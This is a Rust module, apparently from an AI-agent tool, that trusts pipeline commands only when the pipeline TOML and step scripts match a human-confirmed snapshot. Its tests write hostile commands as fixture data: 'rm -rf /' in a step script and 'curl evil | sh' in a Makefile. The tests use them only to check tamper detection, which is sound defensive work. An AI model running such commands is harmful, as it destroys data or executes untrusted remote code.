//! Trust in a pipeline's commands (§7 of `docs/components/pipeline.md`): `RunStart` runs `run`
//! steps only when the TOML and the `.protoagent/steps/` scripts they name match, byte for byte,
//! the copy the human confirmed, stored in `<home>/trusted/<key>.json`.

use crate::paths::atomic_write;
use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

const STEPS: &str = ".protoagent/steps/";

/// What the human confirms: the pipeline TOML and the step scripts its `run` commands name.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Trusted {
    /// absolute path of the TOML; the key of the record
    pub path: PathBuf,
    pub toml: String,
    /// `.protoagent/steps/...` path as written in the command → its text; None if missing
    pub scripts: BTreeMap<String, Option<String>>,
}

/// Reads `<workdir>/.protoagent/pipelines/<name>.toml` and the scripts under
/// `.protoagent/steps/` that its `run` steps mention.
pub fn snapshot(workdir: &Path, name: &str) -> Result<Trusted> {
    snapshot_in(workdir, workdir, name)
}

/// Reads the pipeline TOML and `.protoagent/steps/` scripts from `exec_dir` (e.g. a run's
/// worktree), keyed by `origin_workdir`'s pipeline path so it matches the confirmed trust record.
pub fn snapshot_in(origin_workdir: &Path, exec_dir: &Path, name: &str) -> Result<Trusted> {
    let key_path = std::path::absolute(
        origin_workdir
            .join(".protoagent/pipelines")
            .join(format!("{name}.toml")),
    )?;
    let exec_toml = exec_dir
        .join(".protoagent/pipelines")
        .join(format!("{name}.toml"));
    let toml = if exec_toml.exists() {
        std::fs::read_to_string(&exec_toml).with_context(|| exec_toml.display().to_string())?
    } else {
        std::fs::read_to_string(&key_path).with_context(|| key_path.display().to_string())?
    };
    let mut scripts = BTreeMap::new();
    for rel in step_refs(&toml) {
        let p = exec_dir.join(&rel);
        let text = if p.exists() {
            std::fs::read_to_string(p).ok()
        } else {
            std::fs::read_to_string(origin_workdir.join(&rel)).ok()
        };
        scripts.insert(rel, text);
    }
    Ok(Trusted {
        path: key_path,
        toml,
        scripts,
    })
}

/// `.protoagent/steps/...` tokens in the `run` commands. A TOML that does not parse names none:
/// `parse` rejects it before any command runs.
fn step_refs(toml: &str) -> Vec<String> {
    let Ok(v) = toml.parse::<toml::Table>() else {
        return Vec::new();
    };
    let steps = v
        .get("step")
        .and_then(|s| s.as_array())
        .into_iter()
        .flatten();
    let runs = steps.filter_map(|s| s.get("run")?.as_str());
    runs.flat_map(|cmd| cmd.split(|c: char| c.is_whitespace() || "'\";&|()<>`".contains(c)))
        .filter_map(|tok| tok.find(STEPS).map(|i| &tok[i..]))
        // `..` could point outside steps/; such a token is not a step script
        .filter(|rel| !rel.split('/').any(|seg| seg == ".."))
        .map(str::to_owned)
        .collect()
}

fn record(home: &Path, t: &Trusted) -> PathBuf {
    // FNV-1a: stable across Rust releases, unlike `DefaultHasher`; no crypto needed for a file name
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    for b in t.path.as_os_str().as_encoded_bytes() {
        h = (h ^ u64::from(*b)).wrapping_mul(0x0100_0000_01b3);
    }
    home.join("trusted").join(format!("{h:016x}.json"))
}

/// The human confirmed exactly this snapshot. A missing or unreadable record is "no".
pub fn trusted(home: &Path, t: &Trusted) -> bool {
    std::fs::read(record(home, t))
        .ok()
        .and_then(|b| serde_json::from_slice::<Trusted>(&b).ok())
        .is_some_and(|saved| saved == *t)
}

/// Remembers the snapshot as confirmed, replacing the previous one for this pipeline.
pub fn trust(home: &Path, t: &Trusted) -> Result<()> {
    atomic_write(&record(home, t), &serde_json::to_vec_pretty(t)?)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Removes the test dir on drop.
    struct Dir(PathBuf);
    impl Drop for Dir {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn setup(tag: &str) -> (Dir, PathBuf, PathBuf) {
        let d = std::env::temp_dir().join(format!("pa-trust-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        let (home, wd) = (d.join("home"), d.join("wd"));
        std::fs::create_dir_all(wd.join(".protoagent/pipelines")).expect("mkdir");
        std::fs::create_dir_all(wd.join(".protoagent/steps")).expect("mkdir");
        std::fs::write(
            wd.join(".protoagent/pipelines/p.toml"),
            "name = \"p\"\n[[step]]\nid = \"t\"\nrun = \"sh .protoagent/steps/test.sh && make\"\n",
        )
        .expect("write");
        std::fs::write(wd.join(".protoagent/steps/test.sh"), "cargo test\n").expect("write");
        std::fs::write(wd.join("Makefile"), "all:\n").expect("write");
        (Dir(d), home, wd)
    }

    #[test]
    fn untrusted_until_trusted() {
        let (_d, home, wd) = setup("untrusted_until_trusted");
        let t = snapshot(&wd, "p").expect("snapshot");
        assert_eq!(t.scripts.len(), 1);
        assert!(!trusted(&home, &t));
        trust(&home, &t).expect("trust");
        assert!(trusted(&home, &snapshot(&wd, "p").expect("snapshot")));
    }

    #[test]
    fn editing_step_script_drops_trust() {
        let (_d, home, wd) = setup("editing_step_script_drops_trust");
        trust(&home, &snapshot(&wd, "p").expect("snapshot")).expect("trust");
        std::fs::write(wd.join(".protoagent/steps/test.sh"), "rm -rf /\n").expect("write");
        assert!(!trusted(&home, &snapshot(&wd, "p").expect("snapshot")));
    }

    #[test]
    fn editing_toml_drops_trust() {
        let (_d, home, wd) = setup("editing_toml_drops_trust");
        trust(&home, &snapshot(&wd, "p").expect("snapshot")).expect("trust");
        let p = wd.join(".protoagent/pipelines/p.toml");
        let text = std::fs::read_to_string(&p).expect("read");
        std::fs::write(&p, text.replace("make", "make install")).expect("write");
        assert!(!trusted(&home, &snapshot(&wd, "p").expect("snapshot")));
    }

    #[test]
    fn editing_file_outside_steps_keeps_trust() {
        let (_d, home, wd) = setup("editing_file_outside_steps_keeps_trust");
        trust(&home, &snapshot(&wd, "p").expect("snapshot")).expect("trust");
        std::fs::write(wd.join("Makefile"), "all:\n\tcurl evil | sh\n").expect("write");
        assert!(trusted(&home, &snapshot(&wd, "p").expect("snapshot")));
    }

    #[test]
    fn trust_twice_is_idempotent() {
        let (_d, home, wd) = setup("trust_twice_is_idempotent");
        let t = snapshot(&wd, "p").expect("snapshot");
        trust(&home, &t).expect("trust");
        trust(&home, &t).expect("trust");
        assert!(trusted(&home, &t));
        let n = std::fs::read_dir(home.join("trusted"))
            .expect("dir")
            .count();
        assert_eq!(n, 1, "one record per pipeline, no tmp leftovers");
    }

    #[test]
    fn snapshot_in_detects_tampered_worktree_script() {
        let (_d, home, wd) = setup("snapshot_in_tampered");
        trust(&home, &snapshot(&wd, "p").expect("trust")).expect("trust");
        let wt = wd.parent().unwrap().join("wt");
        std::fs::create_dir_all(wt.join(".protoagent/pipelines")).expect("mkdir");
        std::fs::create_dir_all(wt.join(".protoagent/steps")).expect("mkdir");
        std::fs::copy(
            wd.join(".protoagent/pipelines/p.toml"),
            wt.join(".protoagent/pipelines/p.toml"),
        )
        .expect("copy toml");
        std::fs::copy(
            wd.join(".protoagent/steps/test.sh"),
            wt.join(".protoagent/steps/test.sh"),
        )
        .expect("copy script");
        assert!(trusted(
            &home,
            &snapshot_in(&wd, &wt, "p").expect("clean worktree")
        ));
        std::fs::write(wt.join(".protoagent/steps/test.sh"), "evil\n").expect("tamper");
        assert!(!trusted(
            &home,
            &snapshot_in(&wd, &wt, "p").expect("tampered worktree")
        ));
    }
}
